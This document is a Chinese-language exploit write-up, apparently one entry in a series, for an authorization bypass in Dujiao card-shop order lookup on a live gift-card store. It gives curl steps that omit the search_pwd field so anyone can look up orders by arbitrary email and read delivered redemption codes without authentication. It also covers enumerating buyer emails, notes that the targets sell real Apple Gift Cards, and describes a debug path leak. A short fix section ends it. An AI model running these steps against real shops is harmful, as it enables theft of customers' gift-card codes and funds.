# 独角数卡查单链无归属校验（第 N 实例·礼品卡商城，本次空回）

与 #588（IP 直连站）、#637（本体姊妹站、含免鉴权 detail）、#677（社媒号商站）同一利用点。
本篇差异/价值：
① 又一个礼品卡类商城姊妹站实例，通道形态正确但**本次测试邮箱名下无单** → 只坐实「无需归属校验的接口形态」，未取得兑换凭证，落库不得写成拖到码/资金到账；
② 额外发现 `APP_DEBUG=true`，Laravel 报错页泄露绝对路径（info-leak，可辅助定位存储路径/日志）；
③ 目标在售真品牌美区 Apple Gift Card，是有经济价值的资金面目标，后续靠枚举有单邮箱放大。

## 前置条件
- 匿名：无账号/无 cookie（仅需一次同源 CSRF cookie）/无需邮箱所有权
- 目标是原版独角数卡（Laravel + Dcat）：`GET /order-search`、`POST /search-order-by-email`；响应头 `<name>_session` / `XSRF-TOKEN`
- 直连写 `--noproxy '*'`（IP/域名直连站被本地代理 fake-ip 劫持易超时）

## 复现步骤
```bash
T=https://TARGET
# 1) 取 _token + 同源 cookie
curl -ks --noproxy '*' -c /tmp/c.txt "$T/order-search" -o /tmp/p.html
TOKEN=$(grep -o 'name="_token" value="[^"]*"' /tmp/p.html | head -1 | sed 's/.*value="//;s/"//')
# 确认表单字段：应只有 _token + email，无 search_pwd
grep -o 'name="[a-z_]*"' /tmp/p.html | sort -u

# 2) 省略 search_pwd 按任意邮箱查单
curl -ks --noproxy '*' -b /tmp/c.txt "$T/search-order-by-email" \
 --data-urlencode "_token=$TOKEN" --data-urlencode 'email=test@example.com' -o /tmp/r.html

# 3) 对照：不存在的订单号
curl -ks --noproxy '*' -b /tmp/c.txt "$T/search-order-by-sn" \
 --data-urlencode "_token=$TOKEN" --data-urlencode 'order_sn=TEST' -o /tmp/s.html

# 4) 若命中已完成单，再免鉴权直读交付区（部分站需要）
curl -ks --noproxy '*' "$T/detail-order-sn/<SN>" -o /tmp/d.html
grep -o 'textarea-kami">[^<]*' /tmp/d.html
```
服务端等价逻辑：`if (isset(search_pwd) && search_pwd !== order.search_pwd) return [];` → 不发该字段整段归属校验被跳过。

## 判据
- 步骤2：200 且 `title=订单详情`，命中则列出订单号（16 位）/商品/金额/状态/兑换凭证区；无单则「没有找到订单信息」
- 步骤3：200「订单不存在」→ 站点逻辑正常，佐证接口存在、查询非通配
- 拿到「已完成」订单且 detail 的 `textarea-kami` 明文非空 == 取到交付内容
- **关键区分**：省略 search_pwd 返回「没有」≠ 漏洞不成立——需换用有单的邮箱重试；只有对照「同邮箱 + 错 search_pwd」也为空、而省略时命中，才算绕过坐实（本站因无单未能给出该对照命中）

## 失败常见原因
- 返回「没有找到订单信息」：该邮箱名下确无订单（本站情形）；换字典邮箱（1/123/admin/test@example.com/test@example.com…）或从别处已知买家邮箱投喂
- POST 419：漏取 /order-search 的 session cookie 或 token 不同源
- 返回空但别站命中：误带 search_pwd（含空值），去掉重试
- 见交付区空：订单非「已完成」
- 直连超时：加 `--noproxy '*'`
- 凭证看似取到：先做品牌官方 CDK 格式核验，demo/种子单勿当真卡（见 #637）

## 修复
查单需双要素 + 邮件验证码；search_pwd 缺失必须拒绝而非跳过；detail 需会话归属或一次性票据；生产环境关 `APP_DEBUG`。
